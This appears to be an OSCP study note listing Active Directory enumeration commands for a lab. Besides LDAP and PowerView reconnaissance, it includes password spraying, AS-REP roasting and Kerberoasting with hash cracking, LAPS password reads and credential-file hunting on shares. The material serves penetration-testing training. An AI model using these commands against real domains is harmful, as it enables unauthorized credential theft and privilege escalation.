---
title: Active Directory enumeration
description: LDAP queries, Kerberos enumeration, trust mapping, ACL auditing
tags:
  - enumeration
  - active-directory
  - oscp
  - ad
difficulty: Intermediate
tools:
  - NetExec
  - ldapsearch
  - PowerView
  - BloodHound
  - Kerbrute
---

# Active Directory enumeration

[NetExec documentation](https://www.netexec.wiki/) · [SMB enumeration](https://www.netexec.wiki/smb-protocol/enumeration) · [LDAP user enumeration](https://www.netexec.wiki/ldap-protocol/enumerate-users)

> Use `nxc smb` and `nxc ldap` first for scoped inventory. Keep `ldapsearch` and PowerView as fallbacks when NetExec is unavailable or a query needs more control. Kerberos-specific checks remain in [[OSCP/06-Active-Directory/07-Kerberos-Study-Notes|Kerberos notes]].

## NetExec inventory

```bash
# NXC quick reference: nxc ldap --help
nxc --version  # Installed version
nxc smb --help  # SMB options for this version
nxc ldap --help  # LDAP options for this version
nxc smb <DC_FQDN> -u <USER> -p '<PASSWORD>' --shares  # Inventory shares visible to this lab identity
nxc ldap <DC_FQDN> -u <USER> -p '<PASSWORD>' --users  # Inventory users visible to this lab identity
```

Treat results as inventory. They do not prove access to files, authorization on another service, or administrative rights. Avoid saving real passwords in shell history.

> AD enumeration is critical for understanding the domain structure, finding weak configurations, and planning privilege escalation chains.

## 1. LDAP enumeration

### Fallback: ldapsearch — targeted LDAP queries

#### Discovery phase

```bash
# NXC quick reference: nxc smb --help
# Discover LDAP base (naming contexts)
ldapsearch -x -h <RHOST> -s base namingcontexts
# Output: namingContexts: DC=domain,DC=local

# Query root DSE for server info
ldapsearch -H ldap://<RHOST> -x -s base -b '' "(objectClass=*)" "*" +
# Shows: supportedSASLMechanisms, supportedLDAPVersion, serverName
```

#### User enumeration

```bash
# NXC quick reference: nxc smb --help
# List all users
ldapsearch -x -h <RHOST> -b "DC=<DOMAIN>,DC=<TLD>" "(objectClass=user)" sAMAccountName,userPrincipalName,displayName,mail

# Users in specific OU
ldapsearch -x -h <RHOST> -b "OU=IT,DC=<DOMAIN>,DC=<TLD>" "(objectClass=user)" sAMAccountName
```

#### Group enumeration

```bash
# NXC quick reference: nxc smb --help
# List all groups
ldapsearch -x -h <RHOST> -b "DC=<DOMAIN>,DC=<TLD>" "(objectClass=group)" cn,member

# Members of specific group
ldapsearch -x -h <RHOST> -b "DC=<DOMAIN>,DC=<TLD>" "(cn=Domain Admins)" member

# Nested group membership
ldapsearch -x -h <RHOST> -b "DC=<DOMAIN>,DC=<TLD>" "(memberOf=CN=Domain Admins,CN=Users,DC=<DOMAIN>,DC=<TLD>)"
```

#### Computer enumeration

```bash
# NXC quick reference: nxc smb --help
# List all computers
ldapsearch -x -h <RHOST> -b "DC=<DOMAIN>,DC=<TLD>" "(objectClass=computer)" dNSHostName,operatingSystem,description

# Domain controllers only
ldapsearch -x -h <RHOST> -b "DC=<DOMAIN>,DC=<TLD>" "(primaryGroupID=516)" dNSHostName
```

#### LAPS password discovery

```bash
# NXC quick reference: nxc smb --help
# Search for LAPS passwords (if admin of domain)
ldapsearch -x -h <RHOST> -b "DC=<DOMAIN>,DC=<TLD>" "(ms-MCS-AdmPwd=*)" sAMAccountName,ms-MCS-AdmPwd
```

### Anonymous LDAP binding

```bash
# NXC quick reference: nxc smb --help
# Check if anonymous LDAP bind is allowed
ldapsearch -x -h <RHOST> -b "DC=<DOMAIN>,DC=<TLD>" -w "" 2>&1 | head

# If successful, you can enumerate without credentials
```

---

## 2. Kerberos enumeration

### Kerberos-specific tooling — separate from NXC inventory

```bash
# NXC quick reference: nxc ldap --help
# Enumerate valid AD users (no authentication needed)
./kerbrute userenum -d <DOMAIN> --dc <RHOST> /path/to/userlist.txt -t 100

# Password spray (try one password on all users)
./kerbrute passwordspray -d <DOMAIN> --dc <RHOST> /path/to/userlist.txt "Password123!" -t 50

# Brute force one user (slower, more logging)
./kerbrute bruteuser -d <DOMAIN> --dc <RHOST> /path/to/passwords.txt <USERNAME>
```

### GetNPUsers - AS-REP roasting

```bash
# NXC quick reference: nxc smb --help
# Find users with "Do not require Kerberos preauthentication"
impacket-GetNPUsers <DOMAIN>/ -usersfile users.txt -dc-ip <RHOST> -request

# Crack the hash
hashcat -m 18200 asreproast.txt wordlist.txt
```

---

## 3. Domain trust enumeration

### Trust discovery via LDAP

```bash
# NXC quick reference: nxc ldap --help
# List all trusts
ldapsearch -x -h <RHOST> -b "DC=<DOMAIN>,DC=<TLD>" "(objectClass=trustedDomain)" cn,trustDirection,trustType

# Trust relationship interpretation:
# trustDirection: 0 (disabled), 1 (inbound), 2 (outbound), 3 (bidirectional)
```

### Via PowerView

```powershell
# NXC quick reference: nxc ldap --help
# List domain trusts
Get-DomainTrust

# Map trust relationships
Get-DomainTrust -Domain <DOMAIN1> | Select-Object -Property "SourceName","TargetName","TrustDirection"

# Find forest trusts
Get-ForestTrust -Forest <FOREST>
```

---

## 4. Group policy & DACL enumeration

### Group policy discovery

```bash
# NXC quick reference: nxc ldap --help
# Enumerate Group Policy Objects
ldapsearch -x -h <RHOST> -b "CN=Policies,CN=System,DC=<DOMAIN>,DC=<TLD>" "(objectClass=groupPolicyContainer)" displayName,gPCFileSysPath

# Dangerous settings to look for:
# - Autologon (stored passwords)
# - Scheduled tasks (privilege escalation)
# - File/printer sharing passwords
```

### ACL enumeration (BloodHound)

BloodHound visualizes ACLs and privilege escalation paths:

```bash
# NXC quick reference: nxc ldap --help
# On Windows target, collect AD data
. .\SharpHound.ps1
Invoke-BloodHound -CollectionMethod All,LoggedOn -NoSaveCache

# Transfer .zip to attacker, import into BloodHound
neo4j console     # Start Neo4j (default: http://localhost:7474)
# Import BloodHound data, explore graph
```

### Manual DACL checks

```bash
# NXC quick reference: nxc ldap --help
# Find users/groups with dangerous permissions over OUs/computers
# This requires domain user credentials, use:
# - ADCSKiller for certificate abuse
# - Certify for certificate template enumeration
./Certify.exe cas /ca:<CA_NAME>
./Certify.exe req /template:SubCA /caname:<CA_NAME>
```

---

## 5. Service principal name (SPN) enumeration

### Kerberoasting

```bash
# NXC quick reference: nxc ldap --help
# Find service accounts with spns
ldapsearch -x -h <RHOST> -b "DC=<DOMAIN>,DC=<TLD>" "(servicePrincipalName=*)" servicePrincipalName,sAMAccountName,userAccountControl

# Request TGS for service account
impacket-GetUserSPNs <DOMAIN>/<USERNAME>:<PASSWORD> -dc-ip <RHOST> -request

# Crack the hash
hashcat -m 13100 kerberoast.txt wordlist.txt
```

---

## Fallback: PowerView — Windows-native enumeration

PowerView is a powerful PowerShell module for AD enumeration:

```powershell
# NXC quick reference: nxc ldap --help
# Load PowerView
. .\PowerView.ps1

# User enumeration
Get-DomainUser | Select-Object -Property "samaccountname","description","pwdLastSet"
Get-DomainUser -Spn | Select-Object -Property "samaccountname","serviceprincipalname"

# Group enumeration
Get-DomainGroup | Select-Object -Property "name","description"
Get-DomainGroupMember -Identity "Domain Admins" | Select-Object MemberName

# Computer enumeration
Get-DomainComputer | Select-Object -Property "dnshostname","operatingsystem"
Get-DomainComputer -Spn | Select-Object -Property "dnshostname","serviceprincipalname"

# Forest/trust mapping
Get-ForestDomain
Get-DomainTrust
Get-ForestTrust
```

### PowerSploit / PowerView (Get-Net* aliases)

[PowerSploit](https://powersploit.readthedocs.io/en/latest/Recon/) ships the same functions under the older `Get-Net*` names used in PWK material. Load the module first, then enumerate.

```powershell
# NXC quick reference: nxc ldap --help
# Load the module
powershell -ep bypass                                                             # start PowerShell with execution policy bypassed
Import-Module .\PowerSploit.ps1                                                    # import the module (. .\PowerView.ps1 works the same way)

# Core enumeration
Get-NetDomain                                                                     # show current domain
Get-NetUser                                                                       # enumerate domain users
Get-NetGroup                                                                      # enumerate domain groups
Get-NetComputer | select operatingsystem                                          # enumerate computers, show OS
```

### ACL / ACE enumeration

```powershell
# NXC quick reference: nxc ldap --help
Get-ObjectAcl -Identity <USERNAME>                                                                                           # list access control entries on an object
Convert-SidToName S-1-5-21-1987370270-658905905-1781884369-1104                                                             # resolve a SID to a name
Get-ObjectAcl -Identity "<GROUP>" | ? {$_.ActiveDirectoryRights -eq "GenericAll"} | select SecurityIdentifier,ActiveDirectoryRights    # filter principals holding GenericAll on the object
```

A `GenericAll` ACE returns a `SecurityIdentifier` (a SID). Resolve it with `Convert-SidToName` to learn which principal can abuse the right.

### Local admin access and sessions

```powershell
# NXC quick reference: nxc ldap --help
Find-LocalAdminAccess                                                             # find domain machines where the current user is local admin
Get-NetSession -ComputerName <COMPUTER-NAME>                                      # confirm/enumerate sessions on a target host
```

### Service principal name (SPN) enumeration

```powershell
# NXC quick reference: nxc ldap --help
Get-NetUser -SPN | select samaccountname,serviceprincipalname                     # enumerate accounts with SPNs (Kerberoast candidates)
setspn -L <SERVICE-NAME>                                                          # list SPNs for an account using the built-in tool
```

### Hunting credentials on domain shares

```powershell
# NXC quick reference: nxc ldap --help
Find-InterestingDomainShareFile                                                                   # scan all readable domain shares for sensitive files
Find-InterestingDomainShareFile -Include *cred*,*password*,*config*,*.vmdk,*.kdbx                  # widen the keyword/extension filter
```

Looks across every share the current user can read for credentials, passwords, configs, and VMDK/backup files. [Snaffler](https://github.com/SnaffCon/Snaffler) does the same job faster with better classification when you can run a binary.

---

## 7. Credential harvesting

### LAPS (Local Administrator Password Solution)

```bash
# NXC quick reference: nxc smb --help
# Read LAPS password (if you have permission)
ldapsearch -x -h <RHOST> -b "DC=<DOMAIN>,DC=<TLD>" "(cn=<COMPUTER>)" ms-MCS-AdmPwd | grep -i "ms-MCS-AdmPwd"
```

### Default credentials

Common AD service accounts with weak/default passwords:
- `krbtgt` — Kerberos account (usually strong)
- Service accounts in Group Policy
- IMIS\<service> accounts
- SQL service accounts
- Application pools

---

## 8. Dangerous AD misconfigurations

### Check for:

| Misconfiguration                      | Check                                                                            | Impact                                                    |
|---------------------------------------|----------------------------------------------------------------------------------|-----------------------------------------------------------|
| AS-REP Roastable                      | Kerberos preauthentication disabled                                              | Offline password crack                                    |
| Kerberoastable                        | Service accounts with SPNs                                                       | Offline password crack                                    |
| Unconstrained delegation              | userAccountControl TRUSTED_FOR_DELEGATION                                        | Privilege escalation                                      |
| Resource-based constrained delegation | msDS-AllowedToActOnBehalfOfOtherIdentity                                         | Privilege escalation                                      |
| LAPS readable by domain users         | ms-MCS-AdmPwd readable                                                           | Local admin access                                        |
| gMSA password readable                | Rights to read `msDS-ManagedPassword`                                            | Access as that gMSA; privileges depend on its memberships |
| Certificate template abuse            | Enrollable dangerous templates                                                   | Domain admin privesc                                      |
| Print Spooler lead                    | Service presence alone is insufficient; verify patch/configuration prerequisites | Depends on the confirmed vulnerability                    |

---

## AD enumeration checklist

- [ ] Domain name and FQDN identified
- [ ] Domain controllers located and fingerprinted
- [ ] All users enumerated (especially admins, service accounts)
- [ ] All groups listed, membership mapped
- [ ] All computers enumerated
- [ ] Domain trusts mapped (inbound/outbound)
- [ ] AS-REP roastable users found
- [ ] Kerberoastable service accounts identified
- [ ] LAPS passwords checked (if accessible)
- [ ] Group Policy objects and dangerous settings reviewed
- [ ] Certificate authority and templates enumerated
- [ ] Dangerous delegations identified
- [ ] DACL misconfigurations found (via BloodHound)

---

## Related notes

- [[OSCP/Reference/Active-Directory|AD Attacks]]
- [[OSCP/Reference/Windows#Windows Privilege Escalation|Windows PrivEsc]]
- [[OSCP/Reference/Active-Directory#AD CS (Active Directory Certificate Services)|NTLM Relay]]

---

**Reference note:** examples require target-specific prerequisites and tool-version checks.
